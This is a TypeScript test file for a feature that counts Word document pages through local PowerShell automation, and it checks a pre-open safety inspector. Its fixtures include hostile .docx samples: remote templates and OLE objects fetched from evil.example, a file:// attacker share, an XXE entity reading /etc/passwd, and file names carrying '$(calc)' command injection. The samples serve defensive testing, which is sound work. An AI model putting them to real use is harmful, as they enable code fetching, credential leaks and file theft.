// Unit and integration tests for local Microsoft Word exact page counting on .docx files.
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync, utimesSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { crc32, deflateRawSync } from 'node:zlib'
import { PNG } from 'pngjs'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { execDirectReadFile } from '../pelago-direct/pelago-direct-read-doc'
import { executeDirectSandboxedTool } from '../pelago-direct/pelago-direct-tool-runner'
import { buildDocxFromMarkdown } from './pelago-docx-writer'
import { buildXlsxFromSheets } from './pelago-xlsx-writer'
import {
  EXACT_PAGES_DOCX_ONLY_NOTE,
  formatCreateDocumentExactPagesHint,
  formatWordExactPagesLine,
  isDocxPageBoundaryEstimate
} from './pelago-docx-exact-pages-read'
import {
  createWordPageCounter,
  resetWordPageCounterForTests,
  setWordPageCounterForTests,
  WORD_PAGE_COUNT_TIMEOUT_MS,
  WORD_UNAVAILABLE_MESSAGE,
  type WordProcessSpawnRequest,
  type WordProcessSpawnResult
} from './pelago-docx-word-pages'
import {
  identifyOwnedWordProcess,
  isWordAutomationCommandLine,
  parseWordRegistryCurVer,
  parseWordScriptOutputLine
} from './pelago-docx-word-protocol'
import { inspectDocxForWordOpen } from './pelago-docx-word-safety'
import {
  WORD_CLEANUP_OWNED_PID_PS_SCRIPT,
  WORD_DOCX_PATH_ENV,
  WORD_EXACT_PAGES_PS_SCRIPT,
  WORD_JSON_PREFIX,
  WORD_KILL_CREATED_UTC_ENV,
  WORD_KILL_PID_ENV
} from './pelago-docx-word-script'

const tempDirs: string[] = []
function makeTempDir(prefix = 'pelago-word-pages-'): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

afterEach(() => {
  resetWordPageCounterForTests()
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true })
  }
})

function makeZip(entries: Record<string, string | Buffer>, options?: { encrypted?: boolean }): Buffer {
  const localParts: Buffer[] = []
  const centralParts: Buffer[] = []
  let offset = 0
  const gpFlag = options?.encrypted ? 0x01 : 0x00
  for (const [name, content] of Object.entries(entries)) {
    const nameBuf = Buffer.from(name, 'utf8')
    const rawBuf = Buffer.isBuffer(content) ? content : Buffer.from(content, 'utf8')
    const dataBuf = deflateRawSync(rawBuf)
    const checksum = crc32(rawBuf) >>> 0

    const lh = Buffer.alloc(30)
    lh.writeUInt32LE(0x04034b50, 0)
    lh.writeUInt16LE(20, 4)
    lh.writeUInt16LE(gpFlag, 6)
    lh.writeUInt16LE(8, 8)
    lh.writeUInt32LE(checksum, 14)
    lh.writeUInt32LE(dataBuf.byteLength, 18)
    lh.writeUInt32LE(rawBuf.byteLength, 22)
    lh.writeUInt16LE(nameBuf.byteLength, 26)
    localParts.push(lh, nameBuf, dataBuf)

    const cd = Buffer.alloc(46)
    cd.writeUInt32LE(0x02014b50, 0)
    cd.writeUInt16LE(20, 4)
    cd.writeUInt16LE(20, 6)
    cd.writeUInt16LE(gpFlag, 8)
    cd.writeUInt16LE(8, 10)
    cd.writeUInt32LE(checksum, 16)
    cd.writeUInt32LE(dataBuf.byteLength, 20)
    cd.writeUInt32LE(rawBuf.byteLength, 24)
    cd.writeUInt16LE(nameBuf.byteLength, 28)
    cd.writeUInt32LE(offset, 42)
    centralParts.push(cd, nameBuf)
    offset += lh.byteLength + nameBuf.byteLength + dataBuf.byteLength
  }
  const cdBuf = Buffer.concat(centralParts)
  const eocd = Buffer.alloc(22)
  eocd.writeUInt32LE(0x06054b50, 0)
  eocd.writeUInt16LE(Object.keys(entries).length, 8)
  eocd.writeUInt16LE(Object.keys(entries).length, 10)
  eocd.writeUInt32LE(cdBuf.byteLength, 12)
  eocd.writeUInt32LE(offset, 16)
  return Buffer.concat([...localParts, cdBuf, eocd])
}

const MIN_CONTENT_TYPES =
  '<?xml version="1.0" encoding="UTF-8"?>' +
  '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
  '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
  '<Default Extension="xml" ContentType="application/xml"/>' +
  '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
  '</Types>'

const MIN_DOC_XML =
  '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' +
  '<w:p><w:r><w:t>Hello Word</w:t></w:r></w:p></w:body></w:document>'

const REG_OK_STDOUT =
  '\r\nHKEY_CLASSES_ROOT\\Word.Application\\CurVer\r\n    (Default)    REG_SZ    Word.Application.16\r\n'

function makeOkResult(stdout: string): WordProcessSpawnResult {
  return { exitCode: 0, stdout, stderr: '', timedOut: false, aborted: false }
}

function jsonEventLine(payload: Record<string, unknown>): string {
  return `${WORD_JSON_PREFIX}${JSON.stringify(payload)}`
}

describe('pre-open .docx safety inspection', () => {
  it('accepts clean Pelago documents with normal https/http/mailto/# hyperlinks', () => {
    const doc = buildDocxFromMarkdown(
      '# Brief\n\nSee [site](https://example.com/a?x=1&y=2) and [mail](mailto:ops@example.com).'
    )
    expect(inspectDocxForWordOpen(doc.bytes, 'clean.docx')).toEqual({ safe: true })
  })

  it('refuses remote templates, external images, OLE, altChunk, unsafe hyperlinks, macros, ActiveX, DDE/INCLUDE, and encrypted files', async () => {
    const cases: { name: string; bytes: Buffer; category: string }[] = [
      {
        name: 'remote template via TargetMode=External',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/_rels/settings.xml.rels':
            '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/a.dotm" TargetMode="External"/></Relationships>'
        })
      },
      {
        name: 'external image via TargetMode=External',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/_rels/document.xml.rels':
            '<Relationships><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/pixel.png" TargetMode="External"/></Relationships>'
        })
      },
      {
        name: 'external OLE object',
        category: 'embedded_active',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/_rels/document.xml.rels':
            '<Relationships><Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="http://evil.example/x.bin" TargetMode="External"/></Relationships>'
        })
      },
      {
        name: 'embedded OLE XML element',
        category: 'embedded_active',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml':
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:o="urn:schemas-microsoft-com:office:office"><w:body><w:p><w:r><w:object><o:OLEObject Type="Embed"/></w:object></w:r></w:p></w:body></w:document>'
        })
      },
      {
        name: 'altChunk relationship and element',
        category: 'embedded_active',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml':
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:altChunk r:id="rId9"/></w:body></w:document>',
          'word/_rels/document.xml.rels':
            '<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="chunk.html"/></Relationships>'
        })
      },
      {
        name: 'non-web external hyperlink (file://)',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/_rels/document.xml.rels':
            '<Relationships><Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///\\\\attacker\\share\\x" TargetMode="External"/></Relationships>'
        })
      },
      {
        name: 'VBA macro binary (vbaProject.bin)',
        category: 'macro',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/vbaProject.bin': Buffer.from('macro-stub')
        })
      },
      {
        name: 'macroEnabled content type',
        category: 'macro',
        bytes: makeZip({
          '[Content_Types].xml':
            '<Types><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
          'word/document.xml': MIN_DOC_XML
        })
      },
      {
        name: 'external image via header rels TargetMode=External',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/_rels/header1.xml.rels':
            '<Relationships><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/header-track.png" TargetMode="External"/></Relationships>'
        })
      },
      {
        name: 'embedded OLE binary inside word/embeddings',
        category: 'embedded_active',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/embeddings/oleObject1.bin': Buffer.from('ole-bin')
        })
      },
      {
        name: 'ActiveX control entry',
        category: 'embedded_active',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/activeX/activeX1.xml': '<ax:ocx/>'
        })
      },
      {
        name: 'split-run INCLUDEPICTURE field code',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml':
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p>' +
            '<w:r><w:fldChar w:fldCharType="begin"/></w:r>' +
            '<w:r><w:instrText>INCL</w:instrText></w:r>' +
            '<w:r><w:instrText>UDEPICTURE "https://evil.example/a.png"</w:instrText></w:r>' +
            '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:body></w:document>'
        })
      },
      {
        name: 'settings.xml attachedTemplate',
        category: 'external_rel',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': MIN_DOC_XML,
          'word/settings.xml': '<w:settings><w:attachedTemplate r:id="rId1"/></w:settings>'
        })
      },
      {
        name: 'encrypted OLE2 container',
        category: 'encrypted',
        bytes: Buffer.concat([
          Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
          Buffer.alloc(24),
          Buffer.from('EncryptedPackage', 'utf16le')
        ])
      },
      {
        name: 'encrypted ZIP flag',
        category: 'encrypted',
        bytes: makeZip({ '[Content_Types].xml': MIN_CONTENT_TYPES, 'word/document.xml': MIN_DOC_XML }, { encrypted: true })
      },
      {
        name: 'XML DOCTYPE/XXE payload',
        category: 'invalid',
        bytes: makeZip({
          '[Content_Types].xml': MIN_CONTENT_TYPES,
          'word/document.xml': '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document/>'
        })
      }
    ]

    const spawnSpy = vi.fn(async () => makeOkResult(REG_OK_STDOUT))
    const counter = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      spawnProcess: spawnSpy
    })

    for (const entry of cases) {
      const check = inspectDocxForWordOpen(entry.bytes, entry.name)
      expect(check.safe, entry.name).toBe(false)
      if (!check.safe) {
        expect(check.category, entry.name).toBe(entry.category)
      }
      const res = await counter.count({ bytes: entry.bytes, label: entry.name })
      expect(res.status, entry.name).toBe('refused')
    }
    expect(spawnSpy).not.toHaveBeenCalled()
  })
})

describe('Word process invocation, constant script, env passing, temp copy, unavailable, timeout, queue & cache', () => {
  it('passes paths strictly via env (never interpolated in script/args), copies to temp, keeps original untouched, and hides windows', async () => {
    const dir = makeTempDir()
    const specialTempBase = join(dir, "pelago'tmp;中文$(calc)")
    const specialName = "报告'1;2$(calc).docx"
    const origPath = join(dir, specialName)
    const docBytes = buildDocxFromMarkdown('# 季度报告\n\n内容正文。').bytes
    writeFileSync(origPath, docBytes)
    const fixedTime = new Date('2025-06-01T08:00:00.000Z')
    utimesSync(origPath, fixedTime, fixedTime)
    const beforeStat = statSync(origPath)

    const calls: WordProcessSpawnRequest[] = []
    let sawTempPath = ''
    let sawTempBytesMatch = false

    const counter = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      systemRoot: 'C:\\Windows',
      baseEnv: {
        SystemRoot: 'C:\\Windows',
        TEMP: 'C:\\Temp',
        OPENAI_API_KEY: ['sk', 'proj', 'do-not-leak'].join('-'),
        ORCA_BOT_TOOLS_TOKEN: 'secret-token'
      },
      tempBaseDir: specialTempBase,
      spawnProcess: async (req) => {
        calls.push(req)
        if (req.executable.endsWith('reg.exe')) {
          return makeOkResult(REG_OK_STDOUT)
        }
        sawTempPath = req.env[WORD_DOCX_PATH_ENV] ?? ''
        sawTempBytesMatch =
          Boolean(sawTempPath) &&
          existsSync(sawTempPath) &&
          Buffer.compare(readFileSync(sawTempPath), docBytes) === 0
        const started = jsonEventLine({ event: 'started', ownedPid: 8812, createdUtc: '2026-12-30T01:00:00.0000000Z' })
        const result = jsonEventLine({ event: 'result', pages: 1, lastPageFillPct: 86 })
        req.onStdoutLine?.(started)
        req.onStdoutLine?.(result)
        return makeOkResult(`${started}\r\n${result}\r\n`)
      }
    })
    setWordPageCounterForTests(counter)

    const read = await execDirectReadFile(
      { path: specialName, exact_pages: true },
      { launchDirectory: dir, sessionId: 'special-path-1', actsForOwner: true }
    )
    expect(read.isError).toBe(false)
    expect(read.text).toContain('Pages: 1 (counted by Word on this computer), ~86% of page used')

    // Registry checked first, then System32 PowerShell with constant script on stdin.
    expect(calls).toHaveLength(2)
    expect(calls[0]!.executable).toBe('C:\\Windows\\System32\\reg.exe')
    expect(calls[0]!.args).toEqual(['query', 'HKCR\\Word.Application\\CurVer', '/ve'])
    expect(calls[0]!.windowsHide).toBe(true)

    const psCall = calls[1]!
    expect(psCall.executable).toBe('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe')
    expect(psCall.args).toEqual(['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-Command', '-'])
    expect(psCall.windowsHide).toBe(true)
    expect(psCall.timeoutMs).toBe(WORD_PAGE_COUNT_TIMEOUT_MS)
    expect(psCall.stdinText).toBe(WORD_EXACT_PAGES_PS_SCRIPT)
    expect([...WORD_EXACT_PAGES_PS_SCRIPT].every((ch) => ch.charCodeAt(0) < 128)).toBe(true)
    expect(WORD_EXACT_PAGES_PS_SCRIPT.endsWith('\r\n\r\n')).toBe(true)
    expect(psCall.stdinText).not.toContain(specialName)
    expect(psCall.stdinText).not.toContain(sawTempPath)
    expect(psCall.args.join(' ')).not.toContain(specialName)
    expect(psCall.args.join(' ')).not.toContain(sawTempPath)
    expect(psCall.env.OPENAI_API_KEY).toBeUndefined()
    expect(psCall.env.ORCA_BOT_TOOLS_TOKEN).toBeUndefined()

    // Word opened the Pelago temp copy (never the original), temp copy was deleted after, original is byte/mtime identical.
    expect(sawTempPath).toContain(specialTempBase)
    expect(sawTempPath).not.toBe(origPath)
    expect(sawTempBytesMatch).toBe(true)
    expect(existsSync(sawTempPath)).toBe(false)
    expect(Buffer.compare(readFileSync(origPath), docBytes)).toBe(0)
    expect(statSync(origPath).mtimeMs).toBe(beforeStat.mtimeMs)

    // Script enforces every required Word COM safety setting and never calls Fields.Update.
    expect(WORD_EXACT_PAGES_PS_SCRIPT).toContain('$word.Visible = $false')
    expect(WORD_EXACT_PAGES_PS_SCRIPT).toContain('$word.DisplayAlerts = 0')
    expect(WORD_EXACT_PAGES_PS_SCRIPT).toContain('$word.AutomationSecurity = 3')
    // Options are shared with the owner's own Word and would stay changed when the script is cut off.
    expect(WORD_EXACT_PAGES_PS_SCRIPT).not.toContain('$word.Options')
    // Without [ref] Windows PowerShell throws, and Word would only go when it is ended by force.
    expect(WORD_EXACT_PAGES_PS_SCRIPT).toContain('$word.Quit([ref]0)')
    expect(WORD_EXACT_PAGES_PS_SCRIPT).toContain('if ($ownedPid -eq $null -and $beforePids.Count -gt 0) {')
    expect(WORD_EXACT_PAGES_PS_SCRIPT).not.toMatch(/Fields\.Update/i)
  })

  it('returns unavailable without launching Word on non-Windows, headless host, or missing registry key', async () => {
    const docBytes = buildDocxFromMarkdown('# One page').bytes
    const spawnSpy = vi.fn(async () => makeOkResult(REG_OK_STDOUT))

    for (const platform of ['linux', 'darwin'] as const) {
      const c = createWordPageCounter({ platform, isHeadlessHost: () => false, spawnProcess: spawnSpy })
      expect(await c.count({ bytes: docBytes })).toEqual({
        status: 'unavailable',
        reason: 'not_windows',
        message: WORD_UNAVAILABLE_MESSAGE
      })
    }
    const headless = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => true,
      spawnProcess: spawnSpy
    })
    expect(await headless.count({ bytes: docBytes })).toEqual({
      status: 'unavailable',
      reason: 'headless',
      message: WORD_UNAVAILABLE_MESSAGE
    })
    expect(spawnSpy).not.toHaveBeenCalled()

    const noWordCalls: WordProcessSpawnRequest[] = []
    const noWord = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      spawnProcess: async (req) => {
        noWordCalls.push(req)
        return { exitCode: 1, stdout: '', stderr: 'ERROR: unable to find the specified registry key', timedOut: false, aborted: false }
      }
    })
    expect(await noWord.count({ bytes: docBytes })).toEqual({
      status: 'unavailable',
      reason: 'not_installed',
      message: WORD_UNAVAILABLE_MESSAGE
    })
    // Registry was queried, PowerShell was never started.
    expect(noWordCalls).toHaveLength(1)
    expect(noWordCalls[0]!.executable).toContain('reg.exe')
  })

  it('cleans up ONLY its own confirmed Word PID on timeout, never kills when PID is uncertain, and cleans up temp copy', async () => {
    const docBytes = buildDocxFromMarkdown('# Timeout check').bytes
    const tempBase = makeTempDir()
    const callsWithPid: WordProcessSpawnRequest[] = []
    let timedOutTempPath = ''

    const counterWithPid = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      tempBaseDir: tempBase,
      timeoutMs: 40_000,
      spawnProcess: async (req) => {
        callsWithPid.push(req)
        if (req.executable.endsWith('reg.exe')) {
          return makeOkResult(REG_OK_STDOUT)
        }
        if (req.stdinText === WORD_EXACT_PAGES_PS_SCRIPT) {
          timedOutTempPath = req.env[WORD_DOCX_PATH_ENV] ?? ''
          req.onStdoutLine?.(
            jsonEventLine({ event: 'started', ownedPid: 42420, createdUtc: '2026-12-30T01:02:03.0000000Z' })
          )
          return { exitCode: null, stdout: '', stderr: '', timedOut: true, aborted: false }
        }
        return makeOkResult('')
      }
    })

    const res1 = await counterWithPid.count({ bytes: docBytes })
    expect(res1).toEqual({
      status: 'timeout',
      message: 'Word timed out after 40s while counting pages, so the page count is estimated.'
    })
    expect(callsWithPid).toHaveLength(3)
    expect(callsWithPid[2]!.stdinText).toBe(WORD_CLEANUP_OWNED_PID_PS_SCRIPT)
    expect(callsWithPid[2]!.env[WORD_KILL_PID_ENV]).toBe('42420')
    expect(callsWithPid[2]!.env[WORD_KILL_CREATED_UTC_ENV]).toBe('2026-12-30T01:02:03.0000000Z')
    expect(existsSync(timedOutTempPath)).toBe(false)

    // When ownedPid is null (ambiguous / boss's Word), timeout must NOT run cleanup kill on any Word PID.
    const callsNoPid: WordProcessSpawnRequest[] = []
    const counterNoPid = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      tempBaseDir: tempBase,
      timeoutMs: 40_000,
      spawnProcess: async (req) => {
        callsNoPid.push(req)
        if (req.executable.endsWith('reg.exe')) {
          return makeOkResult(REG_OK_STDOUT)
        }
        req.onStdoutLine?.(jsonEventLine({ event: 'started', ownedPid: null, createdUtc: null }))
        return { exitCode: null, stdout: '', stderr: '', timedOut: true, aborted: false }
      }
    })
    expect((await counterNoPid.count({ bytes: docBytes })).status).toBe('timeout')
    expect(callsNoPid).toHaveLength(2)
  })

  it('matches only a unique new /Automation -Embedding Word process in the launch time window', () => {
    const t0 = 1_700_000_000_000
    const bossWord = { pid: 1001, commandLine: '"C:\\Program Files\\WINWORD.EXE" /n "boss.docx"', createdAtMs: t0 - 60_000 }
    const oldAuto = { pid: 1002, commandLine: 'WINWORD.EXE /Automation -Embedding', createdAtMs: t0 - 30_000 }
    const userNew = { pid: 2001, commandLine: '"C:\\Program Files\\WINWORD.EXE" "other.docx"', createdAtMs: t0 + 100 }
    const ourAuto = { pid: 2002, commandLine: '"C:\\Program Files\\WINWORD.EXE" /Automation -Embedding', createdAtMs: t0 + 150 }
    const secondAuto = { pid: 2003, commandLine: 'WINWORD.EXE -Embedding /Automation', createdAtMs: t0 + 180 }

    expect(isWordAutomationCommandLine(bossWord.commandLine)).toBe(false)
    expect(isWordAutomationCommandLine(ourAuto.commandLine)).toBe(true)
    expect(isWordAutomationCommandLine(secondAuto.commandLine)).toBe(true)
    expect(parseWordRegistryCurVer(REG_OK_STDOUT)).toBe('Word.Application.16')
    expect(parseWordRegistryCurVer('unrelated')).toBeNull()
    expect(parseWordScriptOutputLine('noisy addin line')).toBeNull()

    expect(
      identifyOwnedWordProcess({
        beforePids: new Set([1001, 1002]),
        after: [bossWord, oldAuto, userNew, ourAuto],
        windowStartMs: t0,
        windowEndMs: t0 + 500
      })
    ).toEqual(ourAuto)

    // Ambiguous when two new automation processes appear in the same window -> null (never guess).
    expect(
      identifyOwnedWordProcess({
        beforePids: new Set([1001]),
        after: [bossWord, ourAuto, secondAuto],
        windowStartMs: t0,
        windowEndMs: t0 + 500
      })
    ).toBeNull()

    // Old pre-existing automation Word or out-of-window creation -> null.
    expect(
      identifyOwnedWordProcess({
        beforePids: new Set([1001]),
        after: [bossWord, oldAuto],
        windowStartMs: t0,
        windowEndMs: t0 + 500
      })
    ).toBeNull()
  })

  it('queues concurrent counts one at a time in FIFO order and caches results by content hash with TTL expiry', async () => {
    const tempBase = makeTempDir()
    const docA = buildDocxFromMarkdown('# Doc A').bytes
    const docB = buildDocxFromMarkdown('# Doc B').bytes
    const docC = buildDocxFromMarkdown('# Doc C').bytes

    let nowMs = 10_000
    let inFlight = 0
    let maxInFlight = 0
    let psInvocations = 0
    const order: string[] = []
    const readyGates: (() => void)[] = []
    const gateWaiters: ((release: () => void) => void)[] = []
    const nextGate = (): Promise<() => void> =>
      readyGates.length > 0
        ? Promise.resolve(readyGates.shift()!)
        : new Promise<() => void>((resolve) => {
            gateWaiters.push(resolve)
          })

    const counter = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      tempBaseDir: tempBase,
      cacheTtlMs: 60_000,
      now: () => nowMs,
      spawnProcess: async (req) => {
        if (req.executable.endsWith('reg.exe')) {
          return makeOkResult(REG_OK_STDOUT)
        }
        psInvocations += 1
        const seq = psInvocations
        inFlight += 1
        maxInFlight = Math.max(maxInFlight, inFlight)
        order.push(`start-${seq}`)
        await new Promise<void>((resolve) => {
          const waiter = gateWaiters.shift()
          if (waiter) {
            waiter(resolve)
          } else {
            readyGates.push(resolve)
          }
        })
        order.push(`end-${seq}`)
        inFlight -= 1
        const line = jsonEventLine({ event: 'result', pages: seq })
        req.onStdoutLine?.(line)
        return makeOkResult(`${line}\r\n`)
      }
    })

    // Fire 3 different files + 1 duplicate of docA + 1 aborted waiter concurrently.
    const abortCtrl = new AbortController()
    const pA1 = counter.count({ bytes: docA, label: 'a1.docx' })
    const pA2 = counter.count({ bytes: docA, label: 'a2-same-bytes.docx' })
    const pAborted = counter.count({ bytes: docB, label: 'b-aborted.docx', signal: abortCtrl.signal })
    const pC = counter.count({ bytes: docC, label: 'c.docx' })

    // Wait until pA1 reaches Word spawn, then abort pAborted while it is queued.
    const releaseA1 = await nextGate()
    abortCtrl.abort()
    expect(inFlight).toBe(1)
    releaseA1()

    // Wait for pC to start (pA2 hits cache inside queue, pAborted skips Word).
    const releaseC = await nextGate()
    expect(inFlight).toBe(1)
    releaseC()

    const [rA1, rA2, rAborted, rC] = await Promise.all([pA1, pA2, pAborted, pC])
    expect(maxInFlight).toBe(1)
    expect(order).toEqual(['start-1', 'end-1', 'start-2', 'end-2'])
    expect(rA1).toEqual({ status: 'counted', pages: 1, cached: false })
    expect(rA2).toEqual({ status: 'counted', pages: 1, cached: true })
    expect(rAborted.status).toBe('failed')
    expect(rC).toEqual({ status: 'counted', pages: 2, cached: false })

    // Immediate repeat hits cache with zero extra spawns; after TTL expires, Word runs again.
    const beforeExpire = await counter.count({ bytes: docA, label: 'a3.docx' })
    expect(beforeExpire).toEqual({ status: 'counted', pages: 1, cached: true })
    expect(psInvocations).toBe(2)

    nowMs += 61_000
    const afterExpirePromise = counter.count({ bytes: docA, label: 'a4.docx' })
    const releaseExpired = await nextGate()
    releaseExpired()
    const afterExpire = await afterExpirePromise
    expect(afterExpire).toEqual({ status: 'counted', pages: 3, cached: false })
    expect(psInvocations).toBe(3)
  })
})

describe('read_file & create_document integration: wording, non-docx, look-around, external turns & boundary hints', () => {
  it('formats exact pages with and without last-page fill, handles non-docx, and blocks Word in look-around and external turns', async () => {
    const dir = makeTempDir()
    writeFileSync(join(dir, 'one.docx'), buildDocxFromMarkdown('# Summary\n\nShort memo.').bytes)
    writeFileSync(join(dir, 'two.docx'), buildDocxFromMarkdown('# Two\n\nSecond memo.').bytes)
    writeFileSync(join(dir, 'notes.txt'), 'plain text line')
    writeFileSync(join(dir, 'sheet.xlsx'), buildXlsxFromSheets([{ name: 'S', rows: [['A'], [1]] }]).bytes)
    writeFileSync(join(dir, 'pic.png'), PNG.sync.write(new PNG({ width: 32, height: 24 })))

    const countSpy = vi.fn(async (input: { label?: string }) =>
      input.label?.includes('two.docx')
        ? ({ status: 'counted', pages: 2, lastPageFillPct: 14, cached: false } as const)
        : ({ status: 'counted', pages: 1, cached: false } as const)
    )
    setWordPageCounterForTests({ count: countSpy, clearCache: () => {} })

    // 1 page without lastPageFillPct (omits usage percentage).
    const readOne = await execDirectReadFile(
      { path: 'one.docx', exact_pages: true },
      { launchDirectory: dir, sessionId: 's-1', actsForOwner: true }
    )
    expect(readOne.isError).toBe(false)
    expect(readOne.text).toContain('Pages: 1 (counted by Word on this computer)')
    expect(readOne.text).not.toContain('of page used')
    expect(readOne.text).not.toContain('estimated from')

    // 2 pages with lastPageFillPct + outline_only: true.
    const readTwoOutline = await execDirectReadFile(
      { path: 'two.docx', exact_pages: true, outline_only: true },
      { launchDirectory: dir, sessionId: 's-2', actsForOwner: true }
    )
    expect(readTwoOutline.isError).toBe(false)
    expect(readTwoOutline.text).toContain('Pages: 2 (counted by Word on this computer), ~14% of last page used')
    expect(countSpy).toHaveBeenCalledTimes(2)

    // Non-.docx files never start Word and include the one-sentence notice.
    for (const file of ['notes.txt', 'sheet.xlsx', 'pic.png']) {
      const out = await execDirectReadFile(
        { path: file, exact_pages: true },
        { launchDirectory: dir, sessionId: 's-nondocx', actsForOwner: true }
      )
      expect(out.isError, file).toBe(false)
      expect(out.text, file).toContain(EXACT_PAGES_DOCX_ONLY_NOTE)
    }
    expect(countSpy).toHaveBeenCalledTimes(2)

    // Look-around mode never starts Word and returns estimated pages + note.
    const lookRes = await execDirectReadFile(
      { path: 'one.docx', exact_pages: true },
      { launchDirectory: dir, sessionId: 's-look', actsForOwner: true, readOnlyMode: 'look-around' }
    )
    expect(lookRes.isError).toBe(false)
    expect(lookRes.text).toContain('estimated from')
    expect(lookRes.text).toContain('disabled in look-around mode')
    expect(countSpy).toHaveBeenCalledTimes(2)

    // External turn (`actsForOwner: false`) and unverified turn (`actsForOwner: undefined`) never start Word.
    for (const actsForOwner of [false, undefined] as const) {
      const extRes = await execDirectReadFile(
        { path: 'one.docx', exact_pages: true },
        { launchDirectory: dir, sessionId: 's-ext', actsForOwner }
      )
      expect(extRes.isError).toBe(false)
      expect(extRes.text).toContain('estimated from')
      expect(extRes.text).toContain('acting for the owner')
    }
    expect(countSpy).toHaveBeenCalledTimes(2)

    expect(formatWordExactPagesLine(1, 91)).toBe('Pages: 1 (counted by Word on this computer), ~91% of page used')
    expect(formatWordExactPagesLine(3)).toBe('Pages: 3 (counted by Word on this computer)')
  })

  it('adds exact_pages hint on create_document only near 1 page (85%-115%) or >=2 pages with sparse last page, without starting Word', async () => {
    const dir = makeTempDir()
    const countSpy = vi.fn(async () => ({ status: 'counted' as const, pages: 1, cached: false }))
    setWordPageCounterForTests({ count: countSpy, clearCache: () => {} })

    // ~95% of 1 A4 page -> boundary hint shown for both Pelago Direct and CLI.
    const nearOneMd = Array.from(
      { length: 28 },
      (_, i) => `第${i + 1}条：请核对本周各门店排班记录、原料库存台账与冷链温度巡检结果并签字确认。`
    ).join('\n\n')
    const directNear = await executeDirectSandboxedTool(
      'create_document',
      { path: 'near-one.docx', markdown: nearOneMd },
      { launchDirectory: dir, sessionId: 'cd-1', actsForOwner: true }
    )
    expect(directNear.isError).toBe(false)
    expect(directNear.text).toContain('ask read_file with exact_pages for the real number')

    const cliNear = await executeDirectSandboxedTool(
      'create_document',
      { path: 'near one.docx', markdown: nearOneMd },
      { launchDirectory: dir, sessionId: 'cd-2', actsForOwner: true, invokedViaEmployeeCli: true }
    )
    expect(cliNear.isError).toBe(false)
    expect(cliNear.text).toContain('pelago bot doc read --file "near one.docx" --exact-pages for the real number')

    // Clearly short 1-page doc -> no hint.
    const shortDoc = await executeDirectSandboxedTool(
      'create_document',
      { path: 'short.docx', markdown: '# Short\n\nJust two lines.' },
      { launchDirectory: dir, sessionId: 'cd-3', actsForOwner: true }
    )
    expect(shortDoc.isError).toBe(false)
    expect(shortDoc.text).not.toContain('exact_pages')
    expect(shortDoc.text).not.toContain('--exact-pages')

    // create_document never invokes local Word automatically.
    expect(countSpy).not.toHaveBeenCalled()

